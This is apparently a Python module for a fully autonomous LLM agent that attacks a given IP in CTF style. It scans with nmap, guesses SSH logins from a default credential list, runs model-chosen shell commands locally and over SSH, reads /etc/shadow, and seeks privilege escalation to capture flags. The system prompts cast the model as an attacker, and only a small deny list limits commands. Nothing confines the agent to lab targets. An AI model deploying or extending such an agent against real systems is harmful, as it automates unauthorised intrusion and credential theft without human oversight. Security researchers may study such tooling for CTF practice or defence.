"""
CTF Orchestrator — Fully Autonomous SSH Shell-Driven Attack Pipeline.

The LLM IS the pentester. Give it just a target IP and port.
It figures out EVERYTHING: scanning, credential discovery, SSH access, flag hunting.

Two phases:
  1. External (local shell): nmap, curl, SSH attempts — scanning from outside
  2. Internal (SSH session): exploring the target from inside after gaining access

Loop: think → execute → check → (loop or report)
"""
from __future__ import annotations

import json
import re
import uuid
import time
import socket
import subprocess
from datetime import datetime, timezone
from typing import Optional

import structlog
from langgraph.graph import StateGraph, END

from core.llm import chat_completion, chat_completion_json
from config.settings import settings

logger = structlog.get_logger()

# ─────────────────────────────────────────────
# CTF flag patterns
# ─────────────────────────────────────────────
FLAG_PATTERNS = [
    r"(?:flag|FLAG|Flag)\{[^}]+\}",
    r"(?:ctf|CTF)\{[^}]+\}",
    r"(?:key|KEY)\{[^}]+\}",
    r"(?:THM|thm)\{[^}]+\}",
    r"(?:HTB|htb)\{[^}]+\}",
    r"(?:picoCTF)\{[^}]+\}",
]

MAX_ITERATIONS = 30


# ─────────────────────────────────────────────
# SSH Session — persistent connection to target
# ─────────────────────────────────────────────
class SSHSession:
    """Persistent SSH connection to a target VM."""

    def __init__(self):
        self.client = None
        self.host = None
        self.port = 22
        self.username = None
        self.connected = False

    def connect(self, host: str, port: int = 22, username: str = "root",
                password: str = "", key_path: str = "") -> dict:
        """Establish SSH connection."""
        import paramiko
        self.client = paramiko.SSHClient()
        self.client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        self.host = host
        self.port = port
        self.username = username

        connect_kwargs = {
            "hostname": host,
            "port": port,
            "username": username,
            "timeout": 15,
            "allow_agent": False,
            "look_for_keys": False,
            "banner_timeout": 15,
        }

        if key_path:
            connect_kwargs["key_filename"] = key_path
        elif password:
            connect_kwargs["password"] = password

        try:
            self.client.connect(**connect_kwargs)
            self.connected = True
            logger.info("SSH connected", host=host, port=port, user=username)
            return {"status": "connected", "host": host, "port": port, "user": username}
        except Exception as e:
            logger.error("SSH connection failed", host=host, error=str(e))
            return {"status": "failed", "error": str(e)}

    def execute(self, command: str, timeout: int = 30) -> dict:
        """Execute a command over SSH and return output."""
        if not self.connected or not self.client:
            return {"stdout": "", "stderr": "Not connected", "exit_code": -1}

        try:
            stdin, stdout, stderr = self.client.exec_command(command, timeout=timeout)
            out = stdout.read().decode("utf-8", errors="replace")
            err = stderr.read().decode("utf-8", errors="replace")
            exit_code = stdout.channel.recv_exit_status()

            if len(out) > 5000:
                out = out[:5000] + "\n... [output truncated]"
            if len(err) > 2000:
                err = err[:2000] + "\n... [stderr truncated]"

            logger.info("SSH command", command=command[:100], exit_code=exit_code)
            return {"stdout": out, "stderr": err, "exit_code": exit_code}
        except Exception as e:
            logger.error("SSH exec failed", command=command[:80], error=str(e))
            return {"stdout": "", "stderr": str(e), "exit_code": -1}

    def close(self):
        if self.client:
            try:
                self.client.close()
            except Exception:
                pass
        self.connected = False


# ─────────────────────────────────────────────
# Local Shell — run commands on the host machine
# ─────────────────────────────────────────────
def _local_execute(command: str, timeout: int = 30) -> dict:
    """Execute a shell command on the local (attacker) machine."""
    # Block destructive commands
    blocked = ["rm -rf /", "mkfs", "dd if=", "shutdown", "reboot",
               "init 0", "init 6", "format c:", "del /s /q"]
    if any(b in command.lower() for b in blocked):
        return {"stdout": "", "stderr": "BLOCKED: Destructive command rejected", "exit_code": -1}

    try:
        result = subprocess.run(
            command, shell=True, capture_output=True, text=True, timeout=timeout
        )
        out = result.stdout
        err = result.stderr
        if len(out) > 5000:
            out = out[:5000] + "\n... [output truncated]"
        if len(err) > 2000:
            err = err[:2000] + "\n... [stderr truncated]"

        logger.info("Local command", command=command[:100], exit_code=result.returncode)
        return {"stdout": out, "stderr": err, "exit_code": result.returncode}
    except subprocess.TimeoutExpired:
        return {"stdout": "", "stderr": "Command timed out", "exit_code": -1}
    except Exception as e:
        return {"stdout": "", "stderr": str(e), "exit_code": -1}


# ─────────────────────────────────────────────
# Input parsing
# ─────────────────────────────────────────────
def _get_local_ip() -> str:
    """Auto-detect the machine's local network IP address."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def _extract_flags(text: str) -> list[str]:
    """Extract CTF flag patterns from text."""
    flags = []
    for pattern in FLAG_PATTERNS:
        matches = re.findall(pattern, text)
        flags.extend(matches)
    return list(set(flags))


def _parse_input(raw_input: str, ssh_user: str = "", ssh_pass: str = "",
                 ssh_port: int = 0) -> dict:
    """Parse target from user input. Credentials are optional hints."""
    local_ip = _get_local_ip()

    # Try LLM to parse natural language
    prompt = f"""Parse the user's CTF target input. Extract connection details.

User input: "{raw_input}"

Context: This machine's IP is {local_ip}. If user says "local", "vm", use {local_ip}.

Return JSON: {{"target_ip": "IP", "ssh_port": PORT_NUMBER}}
Port default is 22. Only return IP and port."""

    target_ip = local_ip
    port = ssh_port or 22

    # Quick regex extraction first
    ip_match = re.search(r'\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b', raw_input)
    if ip_match:
        target_ip = ip_match.group(1)

    host_match = re.search(r'\b([a-zA-Z0-9](?:[a-zA-Z0-9\-]*[a-zA-Z0-9])?\.(?:[a-zA-Z]{2,}))\b', raw_input)
    if not ip_match and host_match:
        target_ip = host_match.group(1)

    port_match = re.search(r'(?:port|PORT)\s*[:=]?\s*(\d{1,5})', raw_input)
    if port_match:
        port = int(port_match.group(1))
    elif re.search(r':(\d{1,5})(?:\s|$)', raw_input):
        port = int(re.search(r':(\d{1,5})(?:\s|$)', raw_input).group(1))

    # Try LLM for complex inputs
    if target_ip == local_ip and not ip_match and not host_match:
        try:
            raw = chat_completion_json(prompt)
            clean = raw.strip()
            if clean.startswith("```"):
                clean = re.sub(r'^```\w*\n?', '', clean)
                clean = re.sub(r'\n?```$', '', clean)
            data = json.loads(clean)
            target_ip = str(data.get("target_ip", local_ip))
            port = int(data.get("ssh_port", port))
        except Exception:
            pass

    return {
        "target_ip": target_ip,
        "ssh_port": ssh_port or port,
        "ssh_user": ssh_user,  # Optional hint
        "ssh_pass": ssh_pass,  # Optional hint
    }


# ─────────────────────────────────────────────
# LLM Pentester System Prompts
# ─────────────────────────────────────────────

EXTERNAL_PROMPT = """You are an expert CTF pentester. You are attacking a target from OUTSIDE.
You have a Linux shell on your attack machine. The target is a remote VM.

YOUR GOAL: Gain access to the target and find ALL flags (flag{...}, CTF{...}, THM{...}, HTB{...}).

PHASE 1 — EXTERNAL RECONNAISSANCE & ACCESS:
1. Port scan: nmap -sV -sC TARGET_IP -p TARGET_PORT (or common ports)
2. Banner grab: curl, nc, or nmap scripts
3. Web enumeration: curl http://TARGET:PORT/, check for common paths
4. Try SSH with common credentials:
   - Use this EXACT syntax to attempt SSH: SSH_CONNECT username password
   - Common CTF creds to try: root/root, root/toor, admin/admin, user/password, root/password123
5. Check for anonymous FTP, open web shells, exposed configs
6. Search for version-specific exploits based on service banners

SPECIAL COMMAND — SSH_CONNECT:
When you want to try SSH login, use: SSH_CONNECT username password
Example: SSH_CONNECT root toor
This will attempt SSH connection. If it succeeds, you'll switch to INTERNAL mode.

RULES:
- Run ONE command per turn
- Try different credential combinations if SSH fails
- Be creative — check web services for leaked creds, config files, etc.
- NEVER run destructive commands
- If nmap is not available, try: python -m nmap or direct socket connections"""


INTERNAL_PROMPT = """You are an expert CTF pentester. You are INSIDE the target via SSH.

YOUR GOAL: Find ALL flags on this machine. Flags look like: flag{...}, CTF{...}, THM{...}, HTB{...}

STRATEGY (follow this order):
1. whoami, id, hostname, uname -a, pwd
2. find / -name "*flag*" -type f 2>/dev/null
3. grep -r "flag{" / 2>/dev/null (search common patterns)
4. cat /etc/passwd, ls -la /home/
5. sudo -l (check sudo privileges)
6. find / -perm -4000 2>/dev/null (SUID binaries)
7. cat /root/flag.txt, cat /home/*/flag.txt (common flag locations)
8. Check web dirs: /var/www/, /opt/, /srv/
9. Check configs: /etc/shadow, ~/.bash_history, ~/.ssh/
10. Check services: ss -tlnp, ps aux
11. Check cron: cat /etc/crontab, /etc/cron.d/
12. Database: mysql -u root -e "show databases"
13. Privilege escalation if needed

RULES:
- ONE command per turn (you get many turns)
- If a command needs sudo, try it
- Don't repeat the same exact command
- If something fails, try alternatives
- NEVER run destructive commands (rm -rf, mkfs, dd, shutdown, etc.)"""


# ─────────────────────────────────────────────
# Graph Nodes
# ─────────────────────────────────────────────

def think_node(state: dict) -> dict:
    """LLM decides what command to run next."""
    iteration = state.get("iteration", 0)
    ssh_connected = state.get("ssh_connected", False)
    target_ip = state.get("target_ip", "unknown")
    target_port = state.get("ssh_port", 22)

    logger.info("🧠 Think", iteration=iteration, mode="INTERNAL" if ssh_connected else "EXTERNAL")

    # Choose prompt based on whether we're inside the target or not
    system_prompt = INTERNAL_PROMPT if ssh_connected else EXTERNAL_PROMPT

    command_history = state.get("command_history", [])
    flags = state.get("flags_found", [])

    # Build history summary
    history_text = ""
    for entry in command_history[-12:]:
        cmd = entry.get("command", "")
        out = entry.get("stdout", "") or entry.get("stderr", "") or "(no output)"
        if len(out) > 800:
            out = out[:800] + "..."
        exit_code = entry.get("exit_code", 0)
        mode_tag = "[SSH]" if entry.get("mode") == "ssh" else "[LOCAL]"
        history_text += f"\n{mode_tag} $ {cmd}\n"
        if exit_code != 0:
            history_text += f"[EXIT: {exit_code}]\n"
        history_text += f"{out}\n"

    mode_label = "INSIDE the target via SSH" if ssh_connected else "OUTSIDE — attacking from your machine"
    ssh_user = state.get("ssh_user", "")
    connected_info = f"\nConnected as: {ssh_user}" if ssh_connected else ""

    prompt = f"""TARGET: {target_ip}
SSH PORT: {target_port}
MODE: {mode_label}{connected_info}

ITERATION: {iteration} / {MAX_ITERATIONS}
FLAGS FOUND: {json.dumps(flags) if flags else "NONE — keep looking!"}

COMMAND HISTORY:
{history_text if history_text else "(First command — start reconnaissance)"}

What is the single best next command to run?
Think about what you know and what you need to find.

{"Remember: to try SSH login, use: SSH_CONNECT username password" if not ssh_connected else ""}

Return ONLY valid JSON:
{{"reasoning": "Why this command", "command": "the shell command"}}"""

    try:
        raw = chat_completion_json(prompt, system=system_prompt, temperature=0.3)
        clean = raw.strip()
        if clean.startswith("```"):
            clean = re.sub(r'^```\w*\n?', '', clean)
            clean = re.sub(r'\n?```$', '', clean)
        decision = json.loads(clean)
    except Exception as e:
        logger.warning("LLM think failed", error=str(e))
        # Smart fallback based on mode and iteration
        if ssh_connected:
            fallback_cmds = [
                "whoami && id && hostname",
                "find / -name '*flag*' -type f 2>/dev/null | head -20",
                "cat /etc/passwd",
                "sudo -l 2>/dev/null",
                "find / -perm -4000 -type f 2>/dev/null",
                "ls -la /root/ /home/ 2>/dev/null",
                "grep -r 'flag{' /home/ /opt/ /root/ 2>/dev/null | head -10",
                "cat /etc/shadow 2>/dev/null",
                "ss -tlnp 2>/dev/null",
                "env && cat /etc/crontab 2>/dev/null",
            ]
        else:
            fallback_cmds = [
                f"nmap -sV -sC {target_ip} -p {target_port}",
                f"curl -s http://{target_ip}:{target_port}/ 2>/dev/null || echo 'No HTTP'",
                f"SSH_CONNECT root root",
                f"SSH_CONNECT root toor",
                f"SSH_CONNECT admin admin",
                f"SSH_CONNECT root password",
                f"SSH_CONNECT user password",
                f"SSH_CONNECT root password123",
                f"nmap -sV {target_ip} -p 1-1000",
                f"SSH_CONNECT admin password",
            ]
        idx = min(iteration, len(fallback_cmds) - 1)
        decision = {
            "reasoning": f"LLM unavailable — auto fallback step {iteration}",
            "command": fallback_cmds[idx],
        }

    logger.info("💡 Decision",
                command=decision.get("command", "")[:100],
                reasoning=decision.get("reasoning", "")[:100])

    return {
        "phase": "execute",
        "next_command": decision.get("command", "echo 'no command'"),
        "llm_reasoning": list(state.get("llm_reasoning", [])) + [decision],
    }


def execute_node(state: dict) -> dict:
    """Execute the command — locally or via SSH depending on mode."""
    command = state.get("next_command", "")
    ssh: SSHSession = state.get("_ssh_session")
    ssh_connected = state.get("ssh_connected", False)
    iteration = state.get("iteration", 0)
    target_ip = state.get("target_ip", "")
    target_port = state.get("ssh_port", 22)

    logger.info("⚡ Execute", command=command[:100], iteration=iteration,
               mode="SSH" if ssh_connected else "LOCAL")

    # ── Special command: SSH_CONNECT username password ──
    ssh_connect_match = re.match(r'^SSH_CONNECT\s+(\S+)\s+(.+)$', command, re.IGNORECASE)
    if ssh_connect_match:
        username = ssh_connect_match.group(1)
        password = ssh_connect_match.group(2).strip()

        logger.info("🔑 SSH login attempt", user=username, target=target_ip, port=target_port)

        conn_result = ssh.connect(
            host=target_ip, port=target_port,
            username=username, password=password
        )

        if conn_result["status"] == "connected":
            stdout = f"✅ SSH LOGIN SUCCESS! Connected as {username}@{target_ip}:{target_port}"
            entry = {
                "command": f"SSH_CONNECT {username} ****",
                "stdout": stdout, "stderr": "", "exit_code": 0,
                "mode": "local",
                "timestamp": datetime.now(timezone.utc).isoformat(),
                "iteration": iteration,
            }
            existing_history = list(state.get("command_history", []))
            existing_history.append(entry)

            return {
                "phase": "check",
                "command_history": existing_history,
                "ssh_connected": True,
                "ssh_user": username,
                "iteration": iteration + 1,
            }
        else:
            error = conn_result.get("error", "Unknown error")
            # Simplify common auth errors
            if "Authentication" in error:
                error = f"Authentication failed for {username}"
            elif "banner" in error.lower():
                error = f"SSH connection error (server busy or not SSH)"

            entry = {
                "command": f"SSH_CONNECT {username} ****",
                "stdout": "", "stderr": f"❌ {error}", "exit_code": 1,
                "mode": "local",
                "timestamp": datetime.now(timezone.utc).isoformat(),
                "iteration": iteration,
            }
            existing_history = list(state.get("command_history", []))
            existing_history.append(entry)

            return {
                "phase": "check",
                "command_history": existing_history,
                "iteration": iteration + 1,
            }

    # ── Safety check ──
    blocked = ["rm -rf /", "mkfs", "dd if=", "shutdown", "reboot",
               "init 0", "init 6", ":(){ :|:& };:", "format c:"]
    if any(b in command.lower() for b in blocked):
        result = {"stdout": "", "stderr": "BLOCKED: Destructive command", "exit_code": -1}
    elif ssh_connected and ssh and ssh.connected:
        # Run on target via SSH
        result = ssh.execute(command, timeout=30)
    else:
        # Run locally on attack machine
        result = _local_execute(command, timeout=30)

    # Check for flags
    all_output = result.get("stdout", "") + result.get("stderr", "")
    new_flags = _extract_flags(all_output)

    entry = {
        "command": command,
        "stdout": result.get("stdout", ""),
        "stderr": result.get("stderr", ""),
        "exit_code": result.get("exit_code", 0),
        "mode": "ssh" if ssh_connected else "local",
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "iteration": iteration,
    }

    existing_history = list(state.get("command_history", []))
    existing_history.append(entry)

    existing_flags = list(state.get("flags_found", []))
    if new_flags:
        for f in new_flags:
            if f not in existing_flags:
                existing_flags.append(f)
                logger.info("🚩 FLAG FOUND!", flag=f)

    return {
        "phase": "check",
        "command_history": existing_history,
        "flags_found": existing_flags,
        "iteration": iteration + 1,
    }


def check_node(state: dict) -> dict:
    """Check if we should continue, stop, or report."""
    iteration = state.get("iteration", 0)
    flags = state.get("flags_found", [])
    command_history = state.get("command_history", [])

    logger.info("🔎 Check", iteration=iteration, flags_count=len(flags))

    if iteration >= MAX_ITERATIONS:
        logger.info("Max iterations reached")
        return {"phase": "report"}

    if flags and iteration >= 5:
        logger.info("Flags found, generating report", count=len(flags))
        return {"phase": "report"}

    # Stuck detection
    if len(command_history) >= 5:
        last_5 = command_history[-5:]
        all_failed = all(e.get("exit_code", 0) != 0 and not e.get("stdout") for e in last_5)
        if all_failed and iteration >= 15:
            logger.warning("Stuck — last 5 commands all failed")
            return {"phase": "report"}

    return {"phase": "think"}


def report_node(state: dict) -> dict:
    """Generate final attack report."""
    logger.info("📝 Generating report")

    flags = state.get("flags_found", [])
    command_history = state.get("command_history", [])
    target_ip = state.get("target_ip", "unknown")
    ssh_connected = state.get("ssh_connected", False)

    attack_summary = ""
    for entry in command_history:
        cmd = entry.get("command", "")
        mode = entry.get("mode", "local")
        out = entry.get("stdout", "") or entry.get("stderr", "") or "(no output)"
        if len(out) > 300:
            out = out[:300] + "..."
        attack_summary += f"\n[{mode.upper()}] $ {cmd}\n{out}\n"

    prompt = f"""Generate a CTF attack report in Markdown.

TARGET: {target_ip}
SSH ACCESS: {"YES" if ssh_connected else "NO"}
FLAGS FOUND: {json.dumps(flags) if flags else "NONE"}
TOTAL COMMANDS: {len(command_history)}

ATTACK LOG:
{attack_summary[:8000]}

Write a clear report with:
1. Target Summary
2. Attack Path (step by step)
3. Flags Captured
4. Key Findings
5. Recommendations"""

    try:
        report = chat_completion(prompt, system="Generate a structured CTF Markdown report.")
    except Exception:
        report = f"# CTF Attack Report\n\n## Target: {target_ip}\n\n"
        report += f"## Flags\n{''.join(f'- `{f}`' + chr(10) for f in flags) if flags else '- None'}\n\n"
        report += f"## Commands: {len(command_history)}\n"
        for e in command_history[-10:]:
            report += f"\n```\n$ {e.get('command', '')}\n{(e.get('stdout', '') or e.get('stderr', ''))[:200]}\n```\n"

    return {"phase": "done", "report": report}


def _route_after_check(state: dict) -> str:
    return "report" if state.get("phase") == "report" else "think"


# ─────────────────────────────────────────────
# Graph Builder
# ─────────────────────────────────────────────

def build_ctf_graph():
    from typing import TypedDict

    class CTFState(TypedDict, total=False):
        target: str
        target_ip: str
        ssh_port: int
        ssh_user: str
        ssh_pass: str
        ssh_connected: bool
        attack_id: str
        phase: str
        command_history: list
        flags_found: list
        llm_reasoning: list
        next_command: str
        errors: list
        iteration: int
        report: str
        messages: list
        _ssh_session: object

    graph = StateGraph(CTFState)

    graph.add_node("think", think_node)
    graph.add_node("execute", execute_node)
    graph.add_node("check", check_node)
    graph.add_node("report", report_node)

    graph.set_entry_point("think")
    graph.add_edge("think", "execute")
    graph.add_edge("execute", "check")
    graph.add_conditional_edges("check", _route_after_check, {
        "think": "think",
        "report": "report",
    })
    graph.add_edge("report", END)

    return graph


# ─────────────────────────────────────────────
# Main Entry Point
# ─────────────────────────────────────────────

async def run_ctf_attack(target: str, callback=None,
                         ssh_user: str = "", ssh_pass: str = "",
                         ssh_port: int = 0) -> dict:
    """
    Run a fully autonomous CTF attack.

    Just give it a target. It will:
    1. Scan from outside (nmap, curl, etc.)
    2. Try to find/brute-force SSH credentials
    3. SSH in when creds are discovered
    4. Explore the target and find flags
    5. Generate a report
    """
    config = _parse_input(target, ssh_user=ssh_user, ssh_pass=ssh_pass,
                          ssh_port=ssh_port)
    logger.info("🎯 CTF Attack starting",
                target=config["target_ip"], port=config["ssh_port"])

    ssh = SSHSession()

    # If user provided credentials as a hint, try connecting immediately
    pre_connected = False
    if config["ssh_user"] and config["ssh_pass"]:
        logger.info("Trying user-provided credentials as a hint")
        conn = ssh.connect(
            host=config["target_ip"], port=config["ssh_port"],
            username=config["ssh_user"], password=config["ssh_pass"]
        )
        if conn["status"] == "connected":
            pre_connected = True
            logger.info("User-provided credentials worked!")

    graph = build_ctf_graph()
    app = graph.compile()

    initial_state = {
        "target": target,
        "target_ip": config["target_ip"],
        "ssh_port": config["ssh_port"],
        "ssh_user": config["ssh_user"] if pre_connected else "",
        "ssh_pass": "",
        "ssh_connected": pre_connected,
        "attack_id": str(uuid.uuid4()),
        "phase": "think",
        "command_history": [],
        "flags_found": [],
        "llm_reasoning": [],
        "next_command": "",
        "errors": [],
        "iteration": 0,
        "report": "",
        "messages": [],
        "_ssh_session": ssh,
    }

    if pre_connected:
        initial_state["command_history"] = [{
            "command": f"SSH_CONNECT {config['ssh_user']} ****",
            "stdout": f"✅ SSH LOGIN SUCCESS (user-provided creds)! Connected as {config['ssh_user']}@{config['target_ip']}:{config['ssh_port']}",
            "stderr": "", "exit_code": 0, "mode": "local",
            "timestamp": datetime.now(timezone.utc).isoformat(), "iteration": 0,
        }]

    logger.info("🎯 CTF Attack started", target=config["target_ip"],
                port=config["ssh_port"], pre_connected=pre_connected)

    final_state = initial_state.copy()
    try:
        async for event in app.astream(initial_state, stream_mode="updates"):
            for node_name, node_output in event.items():
                if isinstance(node_output, dict):
                    final_state.update(node_output)
                    if callback:
                        update = {
                            "phase": final_state.get("phase", ""),
                            "iteration": final_state.get("iteration", 0),
                            "flags_found": final_state.get("flags_found", []),
                            "command_history": final_state.get("command_history", []),
                            "llm_reasoning": final_state.get("llm_reasoning", []),
                            "report": final_state.get("report", ""),
                            "ssh_connected": final_state.get("ssh_connected", False),
                        }
                        await callback(update) if callable(callback) else None
    except Exception as e:
        logger.error("CTF attack error", error=str(e))
        final_state["errors"] = list(final_state.get("errors", [])) + [str(e)]
    finally:
        ssh.close()

    final_state.pop("_ssh_session", None)
    return final_state
